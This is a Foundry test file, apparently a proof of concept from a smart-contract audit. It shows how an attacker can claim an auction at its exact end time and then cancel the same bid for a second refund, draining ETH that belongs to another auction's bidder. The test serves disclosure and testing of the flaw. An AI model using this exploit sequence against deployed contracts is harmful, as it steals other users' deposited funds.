// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import "../smart-contracts/AuctionDemo.sol";

// Minimal minter mock: configurable auction end time and status per token.
contract MinterMock {
    mapping(uint256 => uint256) internal endTime;
    mapping(uint256 => bool) internal status;

    function setAuction(uint256 id, uint256 end, bool st) external {
        endTime[id] = end;
        status[id] = st;
    }

    function getAuctionEndTime(uint256 id) external view returns (uint256) {
        return endTime[id];
    }

    function getAuctionStatus(uint256 id) external view returns (bool) {
        return status[id];
    }
}

// Minimal ERC721 mock: ownerOf never reverts, transfer is a no-op.
contract ERC721Mock {
    function ownerOf(uint256) external pure returns (address) {
        return address(0xBEEF);
    }

    function safeTransferFrom(address, address, uint256) external {}
}

// Minimal admins mock: no special admins; winner path drives authorization.
contract AdminsMock {
    function retrieveFunctionAdmin(address, bytes4) external pure returns (bool) {
        return false;
    }

    function retrieveGlobalAdmin(address) external pure returns (bool) {
        return false;
    }
}

contract AuctionDrainTest is Test {
    auctionDemo internal auction;
    MinterMock internal minter;
    ERC721Mock internal gencore;
    AdminsMock internal admins;

    address internal attacker;
    address internal victim;

    uint256 internal end1;
    uint256 internal end2;

    // owner() payout target is this test contract.
    receive() external payable {}

    function setUp() public {
        minter = new MinterMock();
        gencore = new ERC721Mock();
        admins = new AdminsMock();

        auction = new auctionDemo(address(minter), address(gencore), address(admins));

        attacker = vm.addr(1);
        victim = vm.addr(2);

        end2 = block.timestamp + 1000; // attacker's auction ends here
        end1 = block.timestamp + 1000000; // victim's auction still far from ending

        minter.setAuction(1, end1, true);
        minter.setAuction(2, end2, true);

        // Victim deposits funds into the contract for token 1.
        deal(victim, 100 ether);
        vm.prank(victim);
        auction.participateToAuction{value: 10 ether}(1);

        // Attacker bids on token 2.
        deal(attacker, 100 ether);
        vm.prank(attacker);
        auction.participateToAuction{value: 3 ether}(2);
    }

    // Proof: at block.timestamp == auctionEndTime, both claimAuction and
    // cancelAllBids are callable. claimAuction pays out but never marks the
    // winning bid inactive, so the attacker cancels the same bid afterwards and
    // is refunded a second time -- the extra ETH is pulled from funds that
    // belong to an unrelated auction (token 1's victim deposit), draining the
    // contract below the amount it still owes.
    function test_drainAcrossTokensAtBoundary() public {
        // Sanity: contract holds both deposits before the exploit.
        assertEq(address(auction).balance, 13 ether);

        vm.warp(end2); // block.timestamp == auctionEndTime for token 2

        // 1) Winner claims. Owner receives the 3 ETH bid; bid stays active.
        vm.prank(attacker);
        auction.claimAuction(2);

        // 2) Same block, same boundary: attacker cancels the already-claimed bid
        //    and is refunded 3 ETH a second time, taken from token 1's funds.
        vm.prank(attacker);
        auction.cancelAllBids(2);

        uint256 remaining = address(auction).balance;

        // On the vulnerable contract the balance has been drained to 7 ETH,
        // below the 10 ETH the contract still owes token 1's victim.
        assertLt(remaining, 10 ether);
    }
}
